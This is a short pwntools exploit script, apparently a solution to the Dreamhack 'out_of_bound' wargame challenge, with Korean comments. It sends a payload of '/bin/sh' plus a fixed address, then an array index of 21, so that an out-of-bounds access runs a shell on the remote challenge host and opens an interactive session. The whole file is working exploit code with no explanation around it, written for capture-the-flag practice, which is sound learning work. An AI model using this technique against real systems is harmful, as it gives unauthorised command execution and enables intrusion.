from pwn import *

#p = process("./out_of_bound")
p = remote("host3.dreamhack.games", 9864)

# 확인된 주소
name_addr = 0x804a0ac 

# 페이로드: 16바이트를 채운다
# /bin/sh\x00 (8바이트) + name_addr (4바이트) + Padding (4바이트)
payload = b"/bin/sh\x00" + p32(name_addr) + b"AAAA"

# 전송
p.sendafter(b"Admin name: ", payload)

# 인덱스 전송
# scanf가 확실히 숫자로 인식하도록 처리
p.sendlineafter(b"What do you want?: ", b"21")

p.interactive()
